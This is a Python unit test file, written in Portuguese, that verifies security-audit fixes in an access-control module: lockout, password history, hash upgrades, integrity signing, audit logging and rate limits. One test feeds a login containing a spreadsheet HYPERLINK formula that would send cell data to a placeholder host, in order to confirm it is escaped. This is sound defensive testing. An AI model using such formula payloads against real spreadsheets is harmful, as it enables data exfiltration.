# -*- coding: utf-8 -*-
"""Testes das correções da auditoria de segurança de 13/12/2026 que vivem em
acesso.py, painel_admin.py, doe_monitor.py e seguranca.py (sem carregar o
arquivo principal: rodam em segundos).

IDs dos achados: ver o relatório "Relatório de auditoria de segurança — CGAPE".
"""
import datetime as dt
import io
import json
import os
import tempfile
import unittest
from unittest import mock

import openpyxl

from tests import apoio  # noqa: F401  (coloca a raiz do projeto no sys.path)
import acesso
import doe_monitor
import painel_admin
import seguranca

SENHA_ADMIN = "Chave#2026x"
SENHA_MARIA = "Forte#2026a"


class BaseCadastro(unittest.TestCase):
    """Cadastro de usuários numa pasta temporária, com 1 admin e 1 usuária."""

    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.pasta = self.tmp.name
        self.patch_env = mock.patch.dict(os.environ, {
            "CGAPE_SISTEMA_PASTA": self.pasta,
            "LOCALAPPDATA": os.path.join(self.pasta, "local"),
        })
        self.patch_env.start()
        os.environ.pop("CGAPE_CHAVE_INTEGRIDADE", None)
        os.environ.pop("CGAPE_CHAVE_INTEGRIDADE_ARQUIVO", None)
        acesso._invalidar_cache()
        with open(self.caminho(), "w", encoding="utf-8") as f:
            json.dump({"revisao": 1, "usuarios": {}}, f)
        acesso.criar_usuario("gestor.admin", "Gestor", SENHA_ADMIN, secoes=list(acesso.SECOES_TODAS),
                             perfil="admin", exigir_troca=False)
        acesso.criar_usuario("maria.souza", "Maria", SENHA_MARIA, secoes=["PAC", "MON", "PRZ"],
                             exigir_troca=False)

    def tearDown(self):
        acesso._invalidar_cache()
        self.patch_env.stop()
        self.tmp.cleanup()

    def caminho(self):
        return os.path.join(self.pasta, "usuarios.json")

    def ler(self):
        with open(self.caminho(), encoding="utf-8") as f:
            return json.load(f)

    def registro(self, login):
        acesso._invalidar_cache()
        with open(self.caminho(), encoding="utf-8") as f:
            return json.load(f)["usuarios"][login]

    def eventos(self):
        return acesso.ler_eventos_auditoria(limite=5000)


class TesteBloqueioNaTrocaDeSenha(BaseCadastro):
    """A1: a troca de senha não pode servir para testar senhas sem limite."""

    def test_erros_na_troca_bloqueiam_a_conta(self):
        for _ in range(acesso.MAX_TENTATIVAS):
            r = acesso.trocar_senha("maria.souza", "palpite-errado", "Nova#2026b", "Nova#2026b")
            self.assertFalse(r["ok"])
        self.assertTrue(self.registro("maria.souza").get("bloqueado_ate"))
        # Com a conta bloqueada, nem a senha atual certa passa — na troca e no login
        r = acesso.trocar_senha("maria.souza", SENHA_MARIA, "Nova#2026b", "Nova#2026b")
        self.assertFalse(r["ok"])
        self.assertEqual(r["mensagem"], acesso.MENSAGEM_RECUSA)
        self.assertFalse(acesso.entrar("maria.souza", SENHA_MARIA)["ok"])
        self.assertIn("conta_bloqueada", {e["tipo"] for e in self.eventos()})

    def test_conta_bloqueada_pelo_login_tambem_recusa_a_troca(self):
        for _ in range(acesso.MAX_TENTATIVAS):
            acesso.entrar("maria.souza", "errada")
        r = acesso.trocar_senha("maria.souza", SENHA_MARIA, "Nova#2026b", "Nova#2026b")
        self.assertFalse(r["ok"])
        self.assertNotEqual(self.registro("maria.souza")["hash"], "")
        self.assertTrue(acesso._confere(self.registro("maria.souza"), SENHA_MARIA))

    def test_troca_correta_continua_funcionando(self):
        r = acesso.trocar_senha("maria.souza", SENHA_MARIA, "Nova#2026b", "Nova#2026b")
        self.assertTrue(r["ok"], r)
        self.assertTrue(acesso.entrar("maria.souza", "Nova#2026b")["ok"])


class TesteMensagemUnica(BaseCadastro):
    """B6: a resposta não revela se o login existe ou está bloqueado."""

    def test_mesma_mensagem_para_inexistente_errada_e_bloqueada(self):
        m_inexistente = acesso.entrar("ninguem.aqui", "qualquer")["mensagem"]
        m_errada = acesso.entrar("maria.souza", "errada")["mensagem"]
        for _ in range(acesso.MAX_TENTATIVAS):
            acesso.entrar("maria.souza", "errada")
        m_bloqueada = acesso.entrar("maria.souza", SENHA_MARIA)["mensagem"]
        self.assertEqual({m_inexistente, m_errada, m_bloqueada}, {acesso.MENSAGEM_RECUSA})


class TesteVersaoDaSessao(BaseCadastro):
    """A2: mudanças na conta invalidam as sessões abertas."""

    def test_versao_sobe_com_mudancas_sensiveis(self):
        v0 = acesso.sessao_usuario("maria.souza")["versao"]
        acesso.alterar_usuario("maria.souza", cargo="Analista", por="gestor.admin")
        self.assertEqual(acesso.sessao_usuario("maria.souza")["versao"], v0)   # cargo não muda acesso
        acesso.alterar_usuario("maria.souza", secoes=["PAC"], por="gestor.admin")
        v1 = acesso.sessao_usuario("maria.souza")["versao"]
        self.assertGreater(v1, v0)
        self.assertEqual(acesso.sessao_usuario("maria.souza")["secoes"], ["PAC"])
        acesso.trocar_senha("maria.souza", SENHA_MARIA, "Nova#2026b", "Nova#2026b")
        self.assertGreater(acesso.sessao_usuario("maria.souza")["versao"], v1)

    def test_conta_desativada_ou_excluida_nao_tem_sessao(self):
        acesso.alterar_usuario("maria.souza", ativo=False, por="gestor.admin")
        self.assertIsNone(acesso.sessao_usuario("maria.souza"))
        acesso.excluir_usuario("maria.souza", por="gestor.admin")
        self.assertIsNone(acesso.sessao_usuario("maria.souza"))


class TesteHistoricoESenhasExpostas(BaseCadastro):
    """A4: senha exposta vira proibida e a troca é exigida."""

    def test_nao_repete_senha_anterior(self):
        self.assertTrue(acesso.trocar_senha("maria.souza", SENHA_MARIA, "Nova#2026b", "Nova#2026b")["ok"])
        r = acesso.trocar_senha("maria.souza", "Nova#2026b", SENHA_MARIA, SENHA_MARIA)
        self.assertFalse(r["ok"])
        self.assertIn("usadas anteriormente", r["mensagem"])

    def test_senha_exposta_proibida_e_troca_exigida(self):
        exposta = "Vazou#2026z"
        sal = "ab" * 16
        hash_exposto = acesso._hash(exposta, sal, 310_000)
        # a conta ainda usa a senha exposta (hash antigo, 310.000 iterações)
        dados = self.ler()
        dados["usuarios"]["maria.souza"].update(sal=sal, hash=hash_exposto, iteracoes=310_000)
        with open(self.caminho(), "w", encoding="utf-8") as f:
            json.dump(dados, f)
        acesso._invalidar_cache()

        r = acesso.marcar_senha_exposta("maria.souza", sal, hash_exposto, 310_000)
        self.assertTrue(r["troca"])
        self.assertTrue(r["mesma_senha"])
        self.assertEqual(acesso.sessao_usuario("maria.souza")["secoes"], [])   # sem acesso até trocar
        self.assertTrue(acesso.entrar("maria.souza", exposta).get("trocar_senha"))
        r_mesma = acesso.trocar_senha("maria.souza", exposta, exposta, exposta)
        self.assertFalse(r_mesma["ok"])
        self.assertTrue(acesso.trocar_senha("maria.souza", exposta, "Segura#2026q", "Segura#2026q")["ok"])
        # repetir a marcação não duplica o histórico
        acesso.marcar_senha_exposta("maria.souza", sal, hash_exposto, 310_000, forcar_troca=False)
        hist = self.registro("maria.souza")["historico_senhas"]
        self.assertEqual(sum(1 for h in hist if h.get("exposta")), 1)

    def test_script_le_hashes_do_historico_sem_nomes_no_codigo(self):
        import revogar_senhas_expostas as rev
        with open(rev.__file__, encoding="utf-8") as f:
            codigo = f.read()
        self.assertNotRegex(codigo, r"[0-9a-f]{64}")   # nenhum hash copiado para o código
        with mock.patch.object(rev, "_git", side_effect=[
            "abc1234567\n",
            'ITERACOES = 310_000\nUSUARIOS = {\n    "fulano.teste": ("Fulano", "' + "cd" * 16 + '",\n'
            '                     "' + "ef" * 32 + '"),\n}\n',
        ]):
            achados = rev.hashes_expostos()
        self.assertEqual(list(achados), ["fulano.teste"])
        self.assertEqual(achados["fulano.teste"][0]["iteracoes"], 310_000)


class TesteHashEPolitica(BaseCadastro):
    def test_rehash_no_login_e_registro_legado(self):
        # B4: registro antigo (310.000 iterações, ou sem o campo) continua
        # entrando e é refeito com 600.000 no login.
        senha = "Antiga#2026k"
        sal = "12" * 16
        dados = self.ler()
        reg = dados["usuarios"]["maria.souza"]
        reg.update(sal=sal, hash=acesso._hash(senha, sal, 310_000))
        reg.pop("iteracoes", None)
        with open(self.caminho(), "w", encoding="utf-8") as f:
            json.dump(dados, f)
        acesso._invalidar_cache()
        self.assertTrue(acesso.entrar("maria.souza", senha)["ok"])
        novo = self.registro("maria.souza")
        self.assertEqual(novo["iteracoes"], acesso.ITERACOES)
        self.assertNotEqual(novo["sal"], sal)
        self.assertTrue(acesso.entrar("maria.souza", senha)["ok"])

    def test_senha_definida_pelo_admin_segue_politica(self):
        # B5
        with self.assertRaises(ValueError):
            acesso.criar_usuario("joao.silva", "João", "abc12345", exigir_troca=False)   # sem especial
        with self.assertRaises(ValueError):
            acesso.criar_usuario("joao.silva", "João", "Ab#1234", exigir_troca=True)     # 7 caracteres
        with self.assertRaises(ValueError):
            acesso.redefinir_senha("maria.souza", "maria#2026X", exigir_troca=False)      # contém o login
        acesso.criar_usuario("joao.silva", "João", "Prov#2026", exigir_troca=True)
        acesso.redefinir_senha("maria.souza", "Outra#2026p", exigir_troca=False)
        self.assertTrue(acesso.entrar("maria.souza", "Outra#2026p")["ok"])


class TesteIntegridade(BaseCadastro):
    """M8: com a chave de integridade, edição manual do arquivo é recusada."""

    def test_arquivo_adulterado_e_recusado(self):
        with mock.patch.dict(os.environ, {"CGAPE_CHAVE_INTEGRIDADE": "k" * 40}):
            acesso.assinar_cadastro()
            self.assertTrue(acesso.entrar("maria.souza", SENHA_MARIA)["ok"])
            self.assertIn(acesso.CAMPO_ASSINATURA, self.ler())
            # alguém edita o arquivo na pasta da rede e se promove a admin
            dados = self.ler()
            dados["usuarios"]["maria.souza"]["perfil"] = "admin"
            with open(self.caminho(), "w", encoding="utf-8") as f:
                json.dump(dados, f)
            acesso._invalidar_cache()
            sessao = acesso.sessao_usuario("maria.souza")
            self.assertNotEqual((sessao or {}).get("perfil"), "admin")
            with self.assertRaises(OSError):
                acesso.desbloquear("maria.souza", por="gestor.admin")
            self.assertIn("integridade_violada", {e["tipo"] for e in self.eventos()})
            # re-assinado pelo responsável, volta a funcionar
            acesso.assinar_cadastro()
            self.assertEqual(acesso.sessao_usuario("maria.souza")["perfil"], "admin")


class TesteAuditoria(BaseCadastro):
    def test_texto_do_usuario_limpo_e_encurtado(self):
        acesso.entrar("x\nfalso_evento\r" + "y" * 300, "senha")
        ev = [e for e in self.eventos() if e["tipo"] == "login_recusado"][0]
        self.assertNotIn("\n", ev["usuario"])
        self.assertLessEqual(len(ev["usuario"]), 81)

    def test_rodizio_do_arquivo(self):
        with mock.patch.object(acesso, "MAX_BYTES_AUDITORIA", 400):
            for i in range(20):
                acesso.registrar_evento("teste", detalhe="x" * 100)
        arq = acesso.caminho_auditoria_rede()
        self.assertTrue(os.path.exists(arq + ".1"))
        self.assertFalse(os.path.exists(arq + f".{acesso.MAX_ARQUIVOS_AUDITORIA + 1}"))

    def test_formula_no_login_nao_vira_formula_no_excel(self):
        # M2: login digitado com "=" chega à planilha de auditoria como texto
        acesso.entrar('=hyperlink("http://exemplo.invalido/?d="&a1,"ver")', "x")
        sessao = acesso.entrar("gestor.admin", SENHA_ADMIN)["sessao"]
        conteudo, _nome = painel_admin.gerar_relatorio_xlsx_bytes(sessao, self.pasta)
        wb = openpyxl.load_workbook(io.BytesIO(conteudo))
        ws = wb["Acessos_e_Edicoes"]
        for linha in ws.iter_rows(min_row=2):
            for cel in linha:
                self.assertNotEqual(cel.data_type, "f", f"fórmula na célula {cel.coordinate}: {cel.value}")
        valores = [c.value for c in ws["D"]]
        self.assertTrue(any(isinstance(v, str) and v.startswith("'=hyperlink") for v in valores), valores)


class TesteDoe(unittest.TestCase):
    def test_dias_limitado(self):
        # M6: nenhum acesso ao site com pedido fora de 1..DIAS_MAXIMO
        with mock.patch.object(doe_monitor, "_doe_texto") as baixar, \
                mock.patch.object(doe_monitor, "pasta_doe") as pasta:
            for dias in (100000, 0, -5, "abc", True, doe_monitor.DIAS_MAXIMO + 1):
                r = doe_monitor.api_atualizar(dias)
                self.assertFalse(r["ok"], dias)
            baixar.assert_not_called()
            pasta.assert_not_called()


class TesteRotinasSeguranca(unittest.TestCase):
    def test_limitador(self):
        lim = seguranca.LimitadorTaxa()
        self.assertTrue(all(lim.permitir("a", 3, 60)[0] for _ in range(3)))
        ok, espera = lim.permitir("a", 3, 60)
        self.assertFalse(ok)
        self.assertGreaterEqual(espera, 1)
        self.assertTrue(lim.permitir("b", 3, 60)[0])

    def test_estrutura_json(self):
        seguranca.validar_estrutura_json([{"a": [1, 2, "x"]}, None, True])
        aninhado = []
        atual = aninhado
        for _ in range(30):
            atual.append([])
            atual = atual[0]
        for ruim in (aninhado, ["x" * 200_000], [list(range(30000))]):
            with self.assertRaises(seguranca.EstruturaInvalida):
                seguranca.validar_estrutura_json(ruim)

    def test_celula_segura(self):
        for v in ("=1+1", "+1", "-2", "@soma", "\tx"):
            self.assertTrue(seguranca.celula_segura(v).startswith("'"))
        for v in ("texto", 10, -3.5, None, dt.date(2026, 1, 1)):
            self.assertEqual(seguranca.celula_segura(v), v)


if __name__ == "__main__":
    unittest.main()
